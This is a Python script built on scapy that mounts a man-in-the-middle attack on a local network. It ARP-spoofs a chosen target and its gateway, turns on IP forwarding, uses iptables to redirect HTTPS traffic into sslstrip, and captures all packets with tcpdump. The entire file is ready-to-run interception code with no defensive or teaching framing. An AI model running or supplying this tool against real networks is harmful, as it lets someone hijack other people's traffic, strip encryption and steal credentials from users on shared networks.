import os
import sys
import time
import threading
import signal
from datetime import datetime
from scapy.all import *

# Enable IP forwarding
def enable_ip_forwarding():
    os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")

# Disable IP forwarding
def disable_ip_forwarding():
    os.system("echo 0 > /proc/sys/net/ipv4/ip_forward")

# Get MAC address for a given IP address
def get_mac(ip):
    arp_request = ARP(pdst=ip)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast / arp_request
    answered_list = srp(arp_request_broadcast, timeout=5, verbose=False)[0]
    if answered_list:
        return answered_list[0][1].hwsrc
    else:
        print(f"[-] Failed to get MAC address for {ip}")
        return None

# ARP spoofing function
def spoof(target_ip, spoof_ip):
    target_mac = get_mac(target_ip)
    if target_mac is None:
        return
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    send(packet, verbose=False)

# Restore ARP table
def restore(destination_ip, source_ip):
    destination_mac = get_mac(destination_ip)
    source_mac = get_mac(source_ip)
    if destination_mac is None or source_mac is None:
        return
    packet = ARP(op=2, pdst=destination_ip, hwdst=destination_mac, psrc=source_ip, hwsrc=source_mac)
    send(packet, count=4, verbose=False)

# Start SSLStrip
def start_sslstrip():
    os.system("sslstrip -l 8080 &")

# Configure iptables for traffic redirection
def configure_iptables():
    os.system("iptables -t nat -A PREROUTING -p tcp --destination-port 443 -j REDIRECT --to-port 8080")

# Clear iptables rules
def clear_iptables():
    os.system("iptables -t nat -F")

# Start tcpdump to capture packets
def start_tcpdump():
    timestamp = datetime.now().strftime("%d_%b_%Y-%H_%M_%S")
    pcap_file = f"./output/SSLStrip_{timestamp}.pcap"
    os.makedirs("./output", exist_ok=True)
    tcpdump_command = f"tcpdump -i any -w {pcap_file} &"
    os.system(tcpdump_command)
    print(f"Refer {pcap_file} for detail analysis")
    return pcap_file

# Stop tcpdump
def stop_tcpdump():
    os.system("sudo pkill tcpdump")

# ARP spoofing thread
def arp_spoof(target_ip, gateway_ip):
    try:
        while True:
            spoof(target_ip, gateway_ip)
            spoof(gateway_ip, target_ip)
            time.sleep(2)
    except KeyboardInterrupt:
        pass

# Signal handler for clean exit
def signal_handler(sig, frame):
    print("[*] Restoring network settings...")
    restore(target_ip, gateway_ip)
    restore(gateway_ip, target_ip)
    disable_ip_forwarding()
    clear_iptables()
    os.system("sudo pkill sslstrip")
    stop_tcpdump()
    print("[*] Network settings restored. Exiting...")
    sys.exit(0)

# Set up signal handling
signal.signal(signal.SIGINT, signal_handler)

# Main function
if __name__ == "__main__":
    if len(sys.argv) != 3:
        print(f"Usage: {sys.argv[0]} <target_ip> <gateway_ip>")
        sys.exit(1)

    target_ip = sys.argv[1]
    gateway_ip = sys.argv[2]

    # Kill any running instances of sslstrip at the start
    os.system("sudo pkill sslstrip")
    os.system("sudo pkill tcpdump")

    enable_ip_forwarding()
    configure_iptables()
    start_sslstrip()
    pcap_file = start_tcpdump()

    # Start ARP spoofing in a separate thread
    arp_thread = threading.Thread(target=arp_spoof, args=(target_ip, gateway_ip))
    arp_thread.start()

    # Keep the main thread alive
    arp_thread.join()
